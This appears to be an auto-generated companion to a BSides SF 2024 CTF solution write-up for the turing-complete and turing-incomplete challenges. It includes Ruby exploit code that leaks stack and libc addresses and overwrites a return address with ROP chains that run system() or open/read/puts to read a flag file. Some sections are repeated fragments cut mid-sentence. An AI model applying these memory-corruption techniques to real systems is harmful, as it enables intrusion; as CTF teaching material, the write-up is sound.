# turing incomplete

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-EB5780F2C6BF642A`
> Repository: BSidesSF/ctf-2024-release
> Original path: turing-incomplete/solution/README.md
> Source: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/turing-incomplete/solution/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `general`
**Platform:** CTF 2024 Release
**Difficulty:** 

## Description

This is a write-up for turing-complete, turing-incomplete, and turing-incomplete64 from the BSides San Francisco 2024 CTF! turing-complete is a 101-level reversing challenge, and turing-incomplete is a much more difficult exploitation challenge with a very similar structure. turing-incomplete64 is a 64-bit version of turing-incomplete, which isn't necessarily harder, but is different. Let's look at the levels!

## Concept

This is a write-up for turing-complete, turing-incomplete, and turing-incomplete64 from the BSides San Francisco 2024 CTF! turing-complete is a 101-level reversing challenge, and turing-incomplete is a much more difficult exploitation challenge with a very similar structure. turing-incomplete64 is a 64-bit version of turing-incomplete, which isn't necessarily harder, but is different. Let's look at the levels!

## Objective

Reproduce the documented solution for turing incomplete64 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- turing-complete
- turing-complete` (command 2)
- Stash the command
- Leak a stack address

## Tools

file

## Phases

### analysis: `turing-complete`

My ideas doc said "Turing Machine?" from a long time ago. I don't really remember what I was thinking, but what I decided was to make a simple reversing challenge with a finite tape and 4 operations - go left, go right, read, and write. All commands and responses are binary (1s and 0s), which is hinted at by the instructions being a series of binary bits. The actual main loop, in C, is quite simple: Since the flag is on the tape, the challenge is straight forward - just read it! That's where' tu

```c
uint8_t tape[128];

  // ...write the flag to the tape...

  for(;;) {
    uint8_t a = r();
    if(a == 2) break;
    uint8_t b = r();
    if(b == 2) break;

    if(a == 0 && b == 0) {
      ptr++;
    } else if(a == 0 && b == 1) {
      ptr--;
    } else if(a == 1 && b == 0) {
      printf("%08b", *ptr);
    } else if(a == 1 && b == 1) {
      uint8_t value = (r() << 7) | (r() << 6) | (r() << 5) | (r() << 4) | (r() << 3) | (r() << 2) | (r() << 1) | (r() << 0);
      *ptr = value;
    }

    fflush(stdout);
  }
```

### analysis: `turing-complete` (command 2)

My ideas doc said "Turing Machine?" from a long time ago. I don't really remember what I was thinking, but what I decided was to make a simple reversing challenge with a finite tape and 4 operations - go left, go right, read, and write. All commands and responses are binary (1s and 0s), which is hinted at by the instructions being a series of binary bits. The actual main loop, in C, is quite simple: Since the flag is on the tape, the challenge is straight forward - just read it! That's where' tu

```ruby
# Connect to the service
s = TCPSocket.new(host, port)

# Read the instructions
s.gets()

# Skip the part of the tape with boring words
1.upto(40) do
  s.write(RIGHT)
end

# Read each character, move right, and convert it to a character
flag = 1.upto(expected_flag().length).map do
  s.write(PRINT + RIGHT)
  s.read(8).to_i(2).chr
end.join
```

### analysis: Stash the command

First, we need to stash a shell command (we're going to use cat /home/ctf/flag.txt): We move the pointer way to the right so we aren't on a park of the stack that isn't going to get overwritten, then write the payload byte by byte.

```ruby
# Small offset to align us
s.write(RIGHT * 0x3)

# Use some unused stack space to store our command for later
s.write(RIGHT * 1000)

# Write the command to the stack, one byte at a time
COMMAND = "cat /home/ctf/flag.txt\0"
COMMAND.bytes.each do |b|
  write_8_bits_right(s, b)
end

# Go backwards - this rewinds to a point on the stack where we can reliably find
# a stack reference
s.write(LEFT * (1000 + COMMAND.length - 132))
```

### analysis: Leak a stack address

Second, we leak a stack address; starting with the last line from the previous example: From pure experimentation, I determined that the address 132 bytes from the start of the buffer is a stack address. The value points to 0xc4 bytes after the start of our buffer, so if we subtract 0xc4 then add 1000 bytes, we get a pointe to where our command is in memory. We can pass that value to system(), which we'll do later!

```ruby
# Go backwards - this rewinds to a point on the stack where we can reliably find
# a stack reference
s.write(LEFT * (1000 + COMMAND.length - 132))

# Read a stack address
STACK_ADDR = read_32_bits_right(s)

# Calculate where our command is, based on the known address and the 1000-byte
# offset
COMMAND_ADDR = STACK_ADDR - 0xc4 + 1000
puts "Command should be @ %x" % COMMAND_ADDR
```

### analysis: Grab the return address

Third, we leak a libc address (specifically, the return address). Knowing one address in libc.so.6 will let us determine any other address in libc.so.6! So we move up to the return address then read it:

```ruby
# Keep progressing up to the return address
s.write(RIGHT * 40)

# Read the original return address, then go back so we can overwrite it
ACTUAL_RETURN_ADDRESS = read_32_bits_right(s)
s.write(LEFT * 4)
puts 'Return address on the stack: %x' % ACTUAL_RETURN_ADDRESS

# Calculate the base address (ie, start of libc) - that'll let us figure out
# where the functions we want are
BASE_ADDRESS = (ACTUAL_RETURN_ADDRESS - RETURN_ADDRESS)
puts 'Base address: %x' % BASE_ADDRESS
```

**Expected:** return address).

### analysis: Overwrite the return address

And finally, we overwrite the return address (and ensuing stack addresses) with a very simple ROP chain: That'll return to system(), with the first parameter set to the address of the command (that we leaked earlier). system() will run that command, then return into exit() and exit cleanly. That part isn't necessary, I just like being polite! That's pretty much it! Check out the full solution to see how those functions work, if you like.

```ruby
# Set up a small ROP chain to call system, then exit
write_32_bits_right(s, BASE_ADDRESS + SYSTEM) # Return address (from main())
write_32_bits_right(s, BASE_ADDRESS + EXIT) # Return address (from system())
write_32_bits_right(s, COMMAND_ADDR) # First argument to system()
write_32_bits_right(s, 0) # Return address (from exit()) - unused
write_32_bits_right(s, 0) # First argument to exit()
```

**Expected:** return address (and ensuing stack addresses) with a very simple ROP chain: That'll return to system(), with the first parameter set to the address of the command (that we leaked earlier).

### analysis: `turing-incomplete64`

turing-incomplete64 is compiled from the exact same source as turing-incomplete, the only different is that it's compiled in 64-bit mode. The exploit is largely the same as well. The numbers are different, but we leak the stack address and return address and everything identically. The only difference is the actual ROP payload: The first thing you might notice is the POP_RDI_RET and POP_RSI_RET nonsense - that's because the calling convention for amd64 passes arguments in rdi, rsi, rdx. That's d

```ruby
# Do a 3-element ROP chain - I don't know why system() isn't working, but this
# is!

# *** open(file, 0, 0)
write_64_bits_right(s, BASE_ADDRESS + POP_RDI_RET)
write_64_bits_right(s, COMMAND_ADDR)

write_64_bits_right(s, BASE_ADDRESS + POP_RSI_RET)
write_64_bits_right(s, 0)

write_64_bits_right(s, BASE_ADDRESS + POP_RCX_RET)
write_64_bits_right(s, 0)

write_64_bits_right(s, BASE_ADDRESS + OPEN)

# *** read(5, buffer)
write_64_bits_right(s, BASE_ADDRESS + POP_RDI_RET)
write_64_bits_right(s, 5)

write_64_bits_right(s, BASE_ADDRESS + POP_RSI_RET)
write_64_bits_right(s, COMMAND_ADDR)

write_64_bits_right(s, BASE_ADDRESS + POP_RCX_RET)
write_64_bits_right(s, expected_flag().length)

write_64_bits_right(s, BASE_ADDRESS + READ)

# *** puts(buffer)
write_64_bits_right(s, BASE_ADDRESS + POP_RDI_RET)
write_64_bits_right(s, COMMAND_ADDR)

write_64_bits_right(s, BASE_ADDRESS + PUTS)

# *** exit(0)
write_64_bits_right(s, BASE_ADDRESS + POP_RDI_RET)
write_64_bits_right(s, 0)

write_64_bits_right(s, BASE_ADDRESS + EXIT)

# Tell it we're quitting
s.write("q\n")
```

**Expected:** return address and everything identically.

## Source

- Repository: `BSidesSF/ctf-2024-release`
- Path: `turing-incomplete/solution/README.md`
- Commit: `cec10dbf504f0ec5d92672fb51f4dc1299cdca73`
- URL: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/turing-incomplete/solution/README.md
- Source: https://github.com/BSidesSF/ctf-2024-release/blob/cec10dbf504f0ec5d92672fb51f4dc1299cdca73/turing-incomplete64/solution/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
